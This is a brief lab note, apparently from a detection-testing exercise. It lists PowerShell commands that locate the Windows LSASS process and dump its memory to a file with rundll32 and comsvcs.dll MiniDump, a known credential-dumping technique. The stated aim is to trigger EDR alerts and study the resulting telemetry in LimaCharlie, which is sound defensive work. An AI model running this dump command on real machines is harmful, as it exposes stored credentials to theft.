# Attack Simulation Commands

## Identify LSASS Process

```powershell
Get-Process lsass
```

---

# Simulate LSASS Memory Dump

```powershell
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 1436 C:\Windows\Temp\lsass.dmp full
```

---

# Objective

The objective of this simulation was to trigger EDR detections related to credential dumping behavior and analyze generated telemetry inside the LimaCharlie platform.